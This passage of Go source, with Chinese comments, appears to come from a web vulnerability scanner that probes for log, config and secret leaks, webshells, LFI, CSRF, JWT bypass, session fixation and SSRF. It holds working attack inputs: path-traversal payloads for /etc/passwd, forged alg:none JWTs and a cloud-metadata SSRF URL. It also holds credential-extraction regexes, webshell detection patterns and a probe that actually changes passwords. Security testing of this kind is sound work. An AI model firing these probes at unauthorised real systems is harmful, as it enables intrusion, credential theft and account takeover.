func ProbeRuntimeLog(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/data/runtime/Logs/Home/", "/data/mysql_error_trace.inc", "/runtime/log/",
		"/api/SystemFile/GetLogFiles", "/data/runtime/Logs/"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		var resp DeepResponse
		if strings.Contains(p, "GetLogFiles") {
			resp = client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: `{"pageIndex":1,"pageSize":1}`, BodyType: "json", Timeout: opts.Timeout})
		} else {
			resp = client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		}
		rb := decodeUnicode(resp.Body)
		// 回显闸门：本探测器的强特征正则含 mysql_error / Error: / SQLSTATE，
		// 蜜罐回显的 URL 里带着 /data/mysql_error_trace.inc 这类路径，会被直接命中。
		if bodyEchoesRequestURL(rb, u) {
			continue
		}
		rb = stripEchoedRequest(rb, u, "")
		// SPA/前端脚手架里的 runtime 脚本名不是运行日志；必须有实际日志/SQL/文件操作记录。
		strongLog := regexp.MustCompile(`(?i)(SQL:|SHOW COLUMNS|SELECT .* FROM|RootPath|FileName|mysql_error|操作日志|RowGuid|\[20[0-9]{2}-[0-9]{2}-[0-9]{2}[^\n]{0,30}(ERROR|WARN|INFO))`).MatchString(rb)
		if !strongLog {
			strongLog = regexp.MustCompile(`(?i)(Error:|SQLSTATE)`).MatchString(rb) && regexp.MustCompile(`(?i)(数据库|mysql|路径|FileName)`).MatchString(rb)
		}
		if resp.StatusCode == http.StatusOK && !isFrontendHTML(resp) && !isStaticResponse(resp) && strongLog {
			// 提取日志中的实际敏感内容
			sensitiveDetail := ""
			// 提取数据库连接串
			if m := regexp.MustCompile(`(?i)(jdbc:[a-z]+://[^\s"'<>]+)`).FindString(rb); m != "" {
				sensitiveDetail += " 数据库连接串：" + m + "。"
			}
			// 提取 SQL 查询语句（含表名）
			if m := regexp.MustCompile(`(?i)(SELECT\s+\w+\s+FROM\s+\w+)`).FindString(rb); m != "" {
				sensitiveDetail += " SQL 查询语句：" + m + "。"
			}
			// 提取绝对路径
			if m := regexp.MustCompile(`(?i)(/[a-z]+/[a-z]+/[a-z]+\.(php|jsp|aspx|java|py))`).FindString(rb); m != "" {
				sensitiveDetail += " 内部路径：" + m + "。"
			}
			// 提取内网 IP
			if m := regexp.MustCompile(`(?i)(10\.\d+\.\d+\.\d+|172\.(1[6-9]|2\d|3[01])\.\d+\.\d+|192\.168\.\d+\.\d+)`).FindString(rb); m != "" {
				sensitiveDetail += " 内网 IP：" + m + "。"
			}
			// 提取密码/凭据
			if m := regexp.MustCompile(`(?i)(password|passwd|pwd)\s*[=:]\s*["']?(\w{4,})["']?`).FindString(rb); m != "" {
				sensitiveDetail += " 凭据泄露：" + m + "。"
			}
			detail := "运行日志/SQL 错误回溯/文件操作日志匿名可读，泄露内部库表结构/查询语句/绝对路径/内网 IP。"
			if sensitiveDetail != "" {
				detail += sensitiveDetail
			}
			out = append(out, LogicFinding{
				Kind: LogicRuntimeLog, URL: u, Method: "GET",
				Title:    "运行/错误日志未授权泄露",
				Detail:   detail,
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	return out
}

// ---- 源码/连接串泄露 ----
var reSourceCode = regexp.MustCompile(`(?i)(<\?php\s|<\?=\s|require_once\s*\(|\$con\s*=\s*new\s+mysqli|createUser\(|module\.exports|const\s+\w+\s*=\s*require\()`)
var reConnString = regexp.MustCompile(`(?i)(server\s*=\s*[\d.]+.*(UID|user id|password|PWD)\s*=|Data Source=.*Password=|jdbc:(mysql|oracle|sqlserver)://|connectionString\s*=)`)

func DetectSourceOrConnLeak(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	body := resp.Body
	ct := strings.ToLower(resp.Headers.Get("Content-Type"))
	// 源码当静态下载（octet-stream 或 text/plain 含 PHP/JS 源码）
	if (strings.Contains(ct, "octet-stream") || strings.Contains(ct, "text/plain")) && reSourceCode.MatchString(body) {
		// 提取实际源码中的敏感内容
		detail := "服务端源码（PHP/JS）被当静态文件下载，泄露业务逻辑与硬编码凭据。"
		// 提取数据库连接
		if m := regexp.MustCompile(`(?i)(\$con\s*=\s*new\s+mysqli\s*\([^,]+,\s*['"]([^'"]+)['"],\s*['"]([^'"]+)['"])`).FindStringSubmatch(body); m != nil {
			detail += fmt.Sprintf(" 数据库连接：%s/%s。", m[2], m[3])
		}
		// 提取连接串
		if m := regexp.MustCompile(`(?i)(jdbc:[a-z]+://[^\s"'<>]+)`).FindString(body); m != "" {
			detail += " 连接串：" + m + "。"
		}
		// 提取 require/include 的文件名（还原源码结构）
		if m := regexp.MustCompile(`(?i)(require_once|include|include_once)\s*\(\s*['"]([^'"]+)['"]`).FindStringSubmatch(body); len(m) > 1 {
			detail += " 依赖文件：" + m[2] + "。"
		}
		return detail, true
	}
	// 页面/响应明文泄露数据库连接串
	if reConnString.MatchString(body) {
		detail := "响应明文泄露数据库连接串（账号/口令/内网地址）。"
		// 提取实际连接串值
		if m := regexp.MustCompile(`(?i)(jdbc:[a-z]+://[^\s"'<>]+)`).FindString(body); m != "" {
			detail += " 连接串：" + m + "。"
		}
		if m := regexp.MustCompile(`(?i)(Data Source\s*=\s*[^;]+;User ID\s*=\s*[^;]+;Password\s*=\s*([^;]+))`).FindStringSubmatch(body); len(m) > 1 {
			detail += " 密码：" + m[1] + "。"
		}
		return detail, true
	}
	return "", false
}

// ---- 暗链/内容篡改 ----
var reHiddenSpam = regexp.MustCompile(`(?is)(?:display\s*:\s*none|overflow\s*:\s*hidden[^>]*height\s*:\s*[01]px)[^>]*>[^<]*(?:<[^>]+>[^<]*){0,8}<a\s+[^>]*href\s*=\s*["']?https?://`)

func DetectDefacement(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 || isStaticResponse(resp) {
		return "", false
	}
	body := resp.Body
	// 暗链/篡改只判定 HTML 页面；CSS/JS 里的 visibility/overflow 是正常样式。
	if !strings.Contains(strings.ToLower(body), "<html") && !regexp.MustCompile(`(?i)<(body|head|div|a|script)`).MatchString(body) {
		return "", false
	}
	if reHiddenSpam.MatchString(body) {
		return "页面被植入隐藏暗链/混淆外链脚本（SEO 垃圾/内容篡改）", true
	}
	// </html> 之后仍有明确的外部链接/脚本/框架注入才报，普通 div 不算。
	if i := strings.LastIndex(strings.ToLower(body), "</html>"); i >= 0 && i < len(body)-20 {
		tail := body[i+7:]
		if regexp.MustCompile(`(?is)(<a\s+[^>]*href\s*=\s*["']?https?://|<script[^>]*src\s*=\s*["']?https?://|<iframe[^>]*src\s*=\s*["']?https?://)`).MatchString(tail) {
			return "</html> 之后被注入额外链接/脚本（内容篡改）", true
		}
	}
	return "", false
}

// ---- Webshell 后门可读 ----
var reWebshell = regexp.MustCompile(`(?i)(@eval\s*\(\s*\$_(POST|GET|REQUEST)|@preg_replace\s*\(.*/e|base64_decode\s*\(\s*\$_(POST|GET)|assert\s*\(\s*\$_(POST|GET)|\$_(POST|GET)\[.*\]\s*\)\s*;?\s*\?>|Runtime\.getRuntime\(\)\.exec|ProcessBuilder|<%\s*eval|execute\s*\(\s*request)`)

func DetectWebshell(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	if reWebshell.MatchString(resp.Body) {
		return "上传目录存在可匿名读取的 Webshell 后门文件（一句话/图片马源码）", true
	}
	return "", false
}

// ---- 改密无旧密码校验（实际发 POST 验证，不只看表单）----
func ProbePwdChangeNoOld(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, p := range []string{"/admin/Users/updatePwd.aspx", "/admin/updatePwd", "/api/user/updatePwd", "/admin/password"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + p
		// 先 GET 确认表单存在新密码字段
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != http.StatusOK {
			continue
		}
		body := strings.ToLower(resp.Body)
		hasNew := regexp.MustCompile(`(txtpwd_new|txtnewpwd|newpassword|new_password|txtPwd_New|password_new)`).MatchString(body)
		hasOld := regexp.MustCompile(`(oldpwd|old_password|oldpassword|txtpwd_old|原密码|旧密码)`).MatchString(body)
		isLoginOrDeny := regexp.MustCompile(`(?i)(login|signin|sign-in|登录|登陆|access denied|forbidden|未授权|请先登录|会话失效|unauthorized)`).MatchString(body)
		if !hasNew || hasOld || isLoginOrDeny {
			continue
		}
		// 实际发 POST 改密请求（无旧密码），验证是否真的能改
		rnd, _ := randomHex(4)
		newPwd := "jwprobe_pwd_" + rnd
		postBody := fmt.Sprintf("txtpwd_new=%s", url.QueryEscape(newPwd))
		for _, field := range []string{"txtnewpwd", "newpassword", "new_password", "password_new"} {
			if regexp.MustCompile("(?i)" + field).MatchString(body) {
				postBody = field + "=" + url.QueryEscape(newPwd)
				break
			}
		}
		postResp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: postBody, BodyType: "form", Timeout: opts.Timeout})
		postBody2 := decodeUnicode(postResp.Body)
		// 必须有明确的成功响应（不能是登录页/错误页/服务器错误）
		if reAuthFailure.MatchString(postBody2) || reServerFailure.MatchString(postBody2) {
			continue
		}
		if logicLoginSucceeded(postResp) || regexp.MustCompile(`(?i)(修改成功|改密成功|password.*changed|update.*success|密码修改成功)`).MatchString(postBody2) {
			return LogicFinding{
				Kind: LogicPwdChangeNoOld, URL: u, Method: "POST",
				Title:    "改密接口无旧密码校验",
				Detail:   "匿名 POST 改密请求（无旧密码字段）成功修改密码，确认可未授权改密接管账号。",
				Severity: "high", StatusCode: postResp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: postBody, BodyType: "form"}), Response: formatLogicResponse(postResp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 任意账号创建 / 未授权写接口（无害探针证明缺鉴权，不真实写）----
func ProbeUnauthWrite(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	// 登录/注册/退出是公开认证端点，不属于写接口鉴权缺失。
	if logicAuthPath.MatchString(ep.URL) {
		return LogicFinding{}, false
	}
	// 只对写语义端点（save/add/update/create/delete/remove/edit 及常见 CRUD 资源）且基线非鉴权拒绝
	if !regexp.MustCompile(`(?i)(/save|/add|/update|/create|/delete|/remove|/edit|/new|/set|/write|/modify|/operation|/agent|/article|/record|/product|/order|/config|/menu|/link|/user|/workshop|/device)`).MatchString(ep.URL) {
		return LogicFinding{}, false
	}
	if base.StatusCode == http.StatusUnauthorized || base.StatusCode == http.StatusForbidden {
		return LogicFinding{}, false // 有鉴权，不算未授权写
	}
	// 用空/非法 body 触发业务校验错误（证明缺鉴权直达业务层），不提交合法负载避免真实写入
	req := DeepRequest{Method: "POST", URL: ep.URL, Body: "{}", BodyType: "json", Timeout: opts.Timeout}
	resp := client.Do(ctx, req)
	rb := decodeUnicode(resp.Body)
	// 必须出现字段级业务校验或明确成功；SYS_ERROR/服务器忙/通用异常不能证明到达业务层。
	businessValidation := regexp.MustCompile(`(?i)(不能为空|必填|必填项|格式错误|格式不正确|required|invalid (format|phone|id)|校验失败)`).MatchString(rb)
	successWrite := regexp.MustCompile(`(?i)(保存成功|添加成功|操作成功|创建成功|"success"\s*:\s*true|"isok"\s*:\s*true)`).MatchString(rb)
	if resp.StatusCode == http.StatusOK && (businessValidation || successWrite) &&
		!reAuthFailure.MatchString(rb) && (!reServerFailure.MatchString(rb) || businessValidation) {
		return LogicFinding{
			Kind: LogicUnauthWrite, URL: ep.URL, Method: "POST",
			Title:    "写接口缺失鉴权",
			Detail:   "写接口（save/add/update/delete）匿名可达并直达业务层（空负载触发业务校验而非鉴权拒绝），可未授权篡改/新增/删除数据。仅用空负载证明缺鉴权，未真实写入。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 本地文件包含（LFI，只读无害文件）----
func ProbeLFI(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	q := u.Query()
	langKey := ""
	for _, k := range []string{"l", "lang", "lang_val", "file", "page", "template"} {
		if q.Get(k) != "" || regexp.MustCompile(`(?i)(lang|file|page|template)`).MatchString(k) {
			langKey = k
			break
		}
	}
	if langKey == "" {
		return LogicFinding{}, false
	}
	for _, payload := range []string{"../../../../windows/win.ini", "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		nq := url.Values{}
		for k, v := range q {
			nq[k] = v
		}
		nq.Set(langKey, payload)
		nu := *u
		nu.RawQuery = nq.Encode()
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: nu.String(), Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		// 包含执行的证据：win.ini 内容 / passwd 内容 / 文件包含报错泄露路径
		if regexp.MustCompile(`(?i)(\[fonts\]|\[extensions\]|root:.*:0:0:|for inclusion|include\(|failed to open stream|open_basedir)`).MatchString(rb) &&
			(resp.StatusCode == 200 || resp.StatusCode == 500) {
			return LogicFinding{
				Kind: LogicLFI, URL: nu.String(), Method: "GET",
				Title:    "本地文件包含（LFI）",
				Detail:   "语言/文件参数未过滤被拼入 include，可包含任意本地文件（win.ini/passwd 或报错泄露路径），可升级为代码执行。仅只读证明。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: nu.String()}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- CSRF：状态变更 GET 无 CSRF 保护 ----
func ProbeCSRF(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	if !regexp.MustCompile(`(?i)(/save|/update|/delete|/add|/edit|/create|/remove|/set|/operation|/modify|/submit|/do)`).MatchString(u.Path) {
		return LogicFinding{}, false
	}
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u.String(), Timeout: opts.Timeout})
	rb := decodeUnicode(resp.Body)
	if resp.StatusCode == 200 && !looksLikeLoginOrDeny(resp) &&
		!reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
		if regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*(0|200)|"status"\s*:\s*(0|200)|操作成功|修改成功|删除成功|保存成功)`).MatchString(rb) {
			return LogicFinding{
				Kind: LogicCSRF, URL: u.String(), Method: "GET",
				Title:    "状态变更接口缺少 CSRF 保护",
				Detail:   "写语义端点（save/update/delete 等）通过 GET 请求即可执行状态变更，无 CSRF Token 校验，可被跨站请求伪造。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u.String()}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 密码重置操纵 ----
func ProbePwdReset(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/reset-password", "/api/user/reset-password", "/api/account/reset", "/password/reset", "/resetPassword", "/api/password/reset", "/findpass", "/findpass.php"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || isFrontendHTML(resp) {
			continue
		}
		rb := decodeUnicode(resp.Body)
		if !regexp.MustCompile(`(?i)(reset.*password|password.*reset|找回密码|重置密码|resetPassword|forgot.*password|忘记密码)`).MatchString(rb) {
			continue
		}
		// 找回密码页面本来就该公开——「页面可达」不是漏洞，报 high 属于无价值发现。
		// 只有在匿名响应里确实下发了可直接使用的重置令牌/验证码时才报。
		m := reResetTokenLeak.FindStringSubmatch(rb)
		if len(m) < 3 || rePlaceholderValue.MatchString(m[2]) {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicPwdReset, URL: u, Method: "GET",
			Title:    "密码重置令牌泄露",
			Detail:   "找回密码页在匿名响应里直接下发了可用的重置令牌/验证码（" + m[1] + "=" + maskSecret(m[2]) + "），无需邮箱或短信校验即可完成账号接管。",
			Severity: "critical", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// ---- JWT 漏洞 ----
func ProbeJWT(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	cases := []struct {
		token  string
		title  string
		detail string
		paths  []string
	}{
		{
			token:  "eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.",
			title:  "JWT 算法混淆绕过（alg:none）",
			detail: "使用 alg:none 的无签名 JWT 即可访问受保护端点并获取用户数据，JWT 签名校验被绕过，可伪造任意身份。",
			paths:  []string{"/api/user/info", "/api/user/profile", "/api/admin/info", "/api/me", "/user/info", "/profile"},
		},
		{
			token:  "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.c2VjcmV0",
			title:  "JWT 弱签名可伪造",
			detail: "使用弱密钥签名的 JWT 即可访问受保护端点，服务端未校验签名强度，可伪造任意身份。",
			paths:  []string{"/api/user/info", "/api/admin/info", "/api/me"},
		},
	}
	for _, c := range cases {
		if len(out) > 0 {
			break
		}
		for _, p := range c.paths {
			if ctx.Err() != nil {
				break
			}
			u := origin + p
			// 基线：不带任何凭据。必须先证明「这个端点本来是受保护的」，
			// 否则任何公开 JSON 端点都会被判成 JWT 绕过——生产上实测带 token
			// 与不带 token 响应字节数完全相同（均 8397 字节 SPA HTML）。
			base := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
			authed := client.Do(ctx, DeepRequest{
				Method: "GET", URL: u,
				Headers: map[string]string{"Authorization": "Bearer " + c.token},
				Timeout: opts.Timeout,
			})
			if !jwtBypassProven(authed, base) {
				continue
			}
			out = append(out, LogicFinding{
				Kind: LogicJWT, URL: u, Method: "GET",
				Title:    c.title,
				Detail:   c.detail + "（对照：无凭据请求同一端点被拒绝，携带伪造 JWT 后返回身份数据）",
				Severity: "critical", StatusCode: authed.StatusCode,
				Request:  formatLogicRequest(DeepRequest{Method: "GET", URL: u, Headers: map[string]string{"Authorization": "Bearer " + c.token}}),
				Response: formatLogicResponse(authed),
			})
			break
		}
	}
	return out
}

// ---- 会话固定 ----
//
// 判定口径（修正前是误报重灾区）：原实现只要求「返回 200 且 Set-Cookie 里没有
// sid/session/token 字样」就报会话固定。这条规则对静态页、nginx 默认页、任何
// 不下发会话的站点都成立——它证明的是「这个站不用会话」，不是「服务端接受外部
// 指定的会话 ID」。生产上 125 条 session_fixation 基本都是这么来的。
//
// 会话固定要证明的是：服务端**采纳**了攻击者指定的会话标识。因此必须看到
// 响应里出现我们注入的那个值——Set-Cookie 直接回写注入值，或响应体把它当作
// 会话标识回显。看不到就说明服务端压根没理这个参数，不构成漏洞。
func ProbeSessionFixation(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	const injected = "jwfixationprobe7731"
	for _, param := range []string{"sid", "session", "token", "jsessionid", "PHPSESSID"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + "/?" + param + "=" + injected
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || looksLikeLoginOrDeny(resp) {
			continue
		}
		rb := decodeUnicode(resp.Body)
		if reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
			continue
		}
		// 证据 1：服务端把注入值写进了会话 Cookie——这是「采纳外部会话 ID」的直接证明。
		setCookie := resp.Headers.Values("Set-Cookie")
		adopted := false
		for _, sc := range setCookie {
			if strings.Contains(sc, injected) {
				adopted = true
				break
			}
		}
		// 证据 2：响应体把注入值当会话标识回显（部分框架用 URL 重写而非 Cookie）。
		if !adopted && strings.Contains(rb, injected) &&
			regexp.MustCompile(`(?i)(session|sid|token|jsessionid)\s*[=:]\s*["']?`+injected).MatchString(rb) {
			adopted = true
		}
		if !adopted {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicSessionFix, URL: u, Method: "GET",
			Title:    "会话固定（服务端采纳外部指定的会话 ID）",
			Detail:   "向 URL 注入会话参数 " + param + "=" + injected + " 后，服务端在响应中采纳了该值作为会话标识。攻击者可构造携带指定会话 ID 的链接诱导用户访问，从而在用户登录后接管其会话。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// ---- SSRF ----
func ProbeSSRF(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	const ssrfPayload = "http://169.254.169.254/latest/meta-data/"
	for _, p := range []string{"/api/fetch", "/api/proxy", "/api/webhook", "/api/callback", "/api/image", "/proxy", "/fetch", "/api/download?url=", "/api/redirect?url="} {
		if ctx.Err() != nil {
			break
		}
		ssrfURL := origin + p + ssrfPayload
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: ssrfURL, Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode != 200 || looksLikeLoginOrDeny(resp) || isFrontendHTML(resp) ||
			reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
			continue
		}
		// 原实现用 `169\.254\.169\.254|10\.\d+...` 匹配响应体，会命中「蜜罐把
		// 请求 URL 原样回显」——生产上 qiji.wang:6888 就是这么报出 critical 的。
		// 必须先剥掉被回显的 URL/载荷，再只认真实元数据服务的字段名。
		if bodyEchoesRequestURL(rb, ssrfURL) {
			continue
		}
		clean := stripEchoedRequest(rb, ssrfURL, ssrfPayload)
		m := reCloudMetaEvidence.FindString(clean)
		if m == "" {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicSSRF, URL: ssrfURL, Method: "GET",
			Title:    "服务端请求伪造（SSRF）",
			Detail:   "URL 参数被服务端直接请求并回传了云元数据服务的真实字段（" + m + "），可访问内网资源/云元数据，存在 SSRF 漏洞。",
			Severity: "critical", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: ssrfURL}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// ---- 备份/配置文件暴露 ----
var logicBackupPaths = []string{
	"/.env", "/.env.local", "/.env.production", "/config.json", "/config.js", "/application.yml", "/application.properties",
	"/.bak", "/.swp", "/.old", "/~", "/backup.zip", "/backup.tar.gz", "/db.sql", "/dump.sql",
	"/config.php", "/database.yml", "/settings.py", "/.gitignore", "/composer.lock",
}

func ProbeBackupFile(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range logicBackupPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || len(resp.Body) < 20 {
			continue
		}
		rb := decodeUnicode(resp.Body)
		// 备份/配置文件（.env、config.json、*.sql、*.zip）永远不会是 HTML 文档。
		// 这里必须用比 isFrontendHTML 更宽的口径：后者要求页面同时含 <script，
		// 会漏掉「Site Under Constructions」这类不带脚本的占位页——生产上
		// 47.244.18.211/config.json 就是这么被误报成「配置文件暴露」的。
		if isHTMLDocument(resp) {
			continue
		}
		if strings.Contains(p, ".env") && regexp.MustCompile(`(?i)(DB_|DATABASE_|APP_|SECRET_|API_KEY|PASSWORD=|MYSQL_)`).MatchString(rb) {
			detail := "备份/配置文件暴露，未授权可读。"
			if m := regexp.MustCompile(`(?i)(DB_PASS(?:WORD)?\s*=\s*["']?([^"'\s]+))`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " 数据库密码：" + m[1] + "。"
			}
			if m := regexp.MustCompile(`(?i)(API_KEY\s*=\s*["']?([^"'\s]+))`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " API Key：" + m[1] + "。"
			}
			out = append(out, LogicFinding{
				Kind: LogicBackupFile, URL: u, Method: "GET",
				Title:    "配置文件暴露（.env）",
				Detail:   detail,
				Severity: "critical", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
		// 配置项必须以赋值/键值形式出现。原正则用裸词 (datasource|jdbc|connection|
		// password|host|port|username)，其中 `port` 会命中 HTML 里的 `viewport`、
		// `report`、`support`，`host` 会命中 `localhost` 之外的任意包含——生产上
		// 一个占位页就靠 <meta name="viewport"> 命中了「配置文件暴露」。
		if strings.Contains(p, "config") && regexp.MustCompile(`(?i)(datasource|jdbc:|connection\s*string|(?:password|passwd|username|user|host|port|dbname|database)\s*[:=])`).MatchString(rb) {
			out = append(out, LogicFinding{
				Kind: LogicBackupFile, URL: u, Method: "GET",
				Title:    "配置文件暴露",
				Detail:   "配置文件（config.json/application.yml 等）暴露，泄露数据库连接/密钥/内部地址等敏感配置。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
		// 备份/压缩包：必须从响应体证明「这真的是个备份」，不能只看路径里带 backup。
		// 生产上 3 条 critical 全是误报——响应分别是登录超时 JSON、蜜罐回显的
		// 请求 URL、以及「给定关键字不在字典中」的错误信封。
		if strings.Contains(p, "backup") || strings.Contains(p, "db.sql") || strings.Contains(p, "dump") ||
			strings.HasSuffix(p, ".zip") || strings.HasSuffix(p, ".tar.gz") ||
			strings.HasSuffix(p, ".bak") || strings.HasSuffix(p, ".swp") || strings.HasSuffix(p, ".old") {
			title, detail, ok := looksLikeBackupArtifact(resp, rb, u)
			if ok {
				out = append(out, LogicFinding{
					Kind: LogicBackupFile, URL: u, Method: "GET",
					Title:    title,
					Detail:   detail,
					Severity: "critical", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
				})
				break
			}
		}
	}
	return out
}

// ---- 错误页信息泄露 ----
func ProbeErrorPage(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/api/", "/api/nonexistent", "/nonexistent", "/error", "/api/error"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: "{invalid json", BodyType: "json", Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if (resp.StatusCode == 500 || resp.StatusCode == 200) && !isFrontendHTML(resp) {
			if regexp.MustCompile(`(?i)(stack trace|at [a-z]+\.[a-z]+\(|line \d+|/[\w/]+\.(java|py|php|class|js)|SQLSTATE|ORA-\d{5}|SQL:|SHOW COLUMNS|SELECT .* FROM)`).MatchString(rb) {
				detail := "错误页泄露详细信息（堆栈/路径/SQL）。"
				if m := regexp.MustCompile(`(?i)(\/[\w\/]+\.(java|py|php|class|js):\d+)`).FindString(rb); m != "" {
					detail += " 内部路径：" + m + "。"
				}
				if m := regexp.MustCompile(`(?i)(SQLSTATE|ORA-\d{5}|SQL:|SHOW COLUMNS|SELECT .* FROM)`).FindString(rb); m != "" {
					detail += " 数据库错误：" + m + "。"
				}
				out = append(out, LogicFinding{
					Kind: LogicErrorPage, URL: u, Method: "POST",
					Title:    "错误页详细信息泄露",
					Detail:   detail,
					Severity: "medium", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: "{invalid json", BodyType: "json"}), Response: formatLogicResponse(resp),
				})
				break
			}
		}
	}
	return out
}

// ---- JS 中硬编码密钥/凭据 ----
func ProbeJSKey(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	jsPaths := []string{"/static/js/app.js", "/js/app.js", "/static/main.js", "/assets/app.js", "/app.js", "/main.js"}
	for _, p := range jsPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || isFrontendHTML(resp) {
			continue
		}
		rb := decodeUnicode(resp.Body)
		if regexp.MustCompile(`(?i)(api[_-]?key\s*[:=]\s*["'][a-z0-9]{16,}["']|secret\s*[:=]\s*["'][^"']{8,}["']|password\s*[:=]\s*["'][^"']{4,}["']|token\s*[:=]\s*["'][a-z0-9._-]{20,}["']|AKIA[0-9A-Z]{16}|sk_live_[a-z0-9]{20,})`).MatchString(rb) {
			detail := "前端 JS 中硬编码密钥/凭据，泄露 API Key/密码/Token。"
			if m := regexp.MustCompile(`(?i)(api[_-]?key\s*[:=]\s*["']([a-z0-9]{16,})["'])`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " API Key：" + m[1] + "。"
			}
			if m := regexp.MustCompile(`(?i)(password\s*[:=]\s*["']([^"']{4,})["'])`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " 密码：" + m[1] + "。"
			}
			if m := regexp.MustCompile(`(?i)(token\s*[:=]\s*["']([a-z0-9._-]{20,})["'])`).FindStringSubmatch(rb); len(m) > 1 {
